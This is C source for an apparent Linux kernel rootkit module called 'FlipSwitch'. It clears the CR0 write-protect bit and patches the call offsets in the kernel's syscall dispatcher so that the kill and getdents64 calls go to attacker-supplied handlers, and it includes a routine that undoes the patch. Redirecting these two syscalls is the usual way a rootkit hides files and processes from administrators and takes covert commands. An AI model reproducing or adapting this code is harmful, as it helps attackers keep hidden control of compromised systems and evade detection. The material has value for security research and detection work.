
#include "flipswitch.h"

unsigned long *kill_patch_addr = NULL;
unsigned long *getdents_patch_addr = NULL;
int32_t kill_original_offset = 0;
int32_t getdents_original_offset = 0;



static inline void write_forced_cr0(unsigned long val) {
    unsigned long __force_order;
    asm volatile("mov %0, %%cr0" 
        : "+r"(val), "+m"(__force_order));
}

static inline void unprotect_memory(void) {
    unsigned long cr0 = read_cr0();
    clear_bit(16, &cr0);
    write_forced_cr0(cr0); 
}

static inline void protect_memory(void) {
    unsigned long cr0 = read_cr0();
    set_bit(16, &cr0);
    write_forced_cr0(cr0);  
}

int install_patch(void) {
    unsigned long dispatcher_addr;
    unsigned char *p;
    size_t i;
    int32_t offset;
    int32_t new_offset;
    unsigned long target;
    int patched_count = 0;
    unsigned long flags;

    dispatcher_addr = kallsyms_lookup_name_ref("x64_sys_call");
    if (!dispatcher_addr) {
        dispatcher_addr = kallsyms_lookup_name_ref("entry_SYSCALL_64_after_hwframe");
    }

    if (!dispatcher_addr) {
        pr_err("FlipSwitch: Could not find syscall dispatcher symbol.\n");
        return -ENOENT;
    }

    pr_info("FlipSwitch: Scanning dispatcher at 0x%lx\n", dispatcher_addr);
    p = (unsigned char *)dispatcher_addr;

    for (i = 0; i < DUMP_SIZE - 4; ++i) {
        if (p[i] == 0xE8) {
            offset = *(int32_t *)(p + i + 1);
            
            target = (unsigned long)(p + i + 5 + offset);

            if (target == sys_kill_addr){
                pr_info("FlipSwitch: kill TARGET ACQUIRED at offset %d\n", i);
                kill_patch_addr = (unsigned long *)(p + i + 1);
                kill_original_offset = offset;

                new_offset = (int32_t)(kill_addr - (unsigned long)(p + i + 5));

                pr_info("FlipSwitch: Overwriting kernel text at 0x%lx, writing offset 0x%lx, with new offset 0x%lx\n",kill_patch_addr, offset, new_offset);
                local_irq_save(flags);
                unprotect_memory();
                *(int32_t *)kill_patch_addr = new_offset;
                protect_memory();
                local_irq_restore(flags);
                patched_count++;
            } else if (target == sys_getdents_addr){
                pr_info("FlipSwitch: getdents64 TARGET ACQUIRED at offset %d\n", i);
                getdents_patch_addr = (unsigned long *)(p + i + 1);
                getdents_original_offset = offset;

                new_offset = (int32_t)(getdents_addr - (unsigned long)(p + i + 5));

                pr_info("FlipSwitch: Overwriting kernel text at 0x%lx, writing offset 0x%lx, with new offset 0x%lx\n",getdents_patch_addr, offset, new_offset);
                local_irq_save(flags);
                unprotect_memory();
                *(int32_t *)getdents_patch_addr = new_offset;
                protect_memory();
                local_irq_restore(flags);
                patched_count++;
            }
        }
    }

    if (patched_count > 0){
        pr_info("FlipSwitch: Successfully patched %d locations.\n", patched_count);
        return 0; 
    }
    pr_err("FlipSwitch: Target syscall call-site not found in dispatcher.\n");
    return -ENOTSUPP;
}

void remove_patch(void) {
    unsigned long flags;

    if (kill_patch_addr) {
        pr_info("FlipSwitch: Restoring kill original text segment...\n");
        local_irq_save(flags);
        unprotect_memory();
        *(int32_t *)kill_patch_addr = kill_original_offset;
        protect_memory();
        local_irq_restore(flags);
    }

    if (getdents_patch_addr) {
        pr_info("FlipSwitch: Restoring getdents original text segment...\n");
        local_irq_save(flags);
        unprotect_memory();
        *(int32_t *)getdents_patch_addr = getdents_original_offset;
        protect_memory();
        local_irq_restore(flags);
    }
}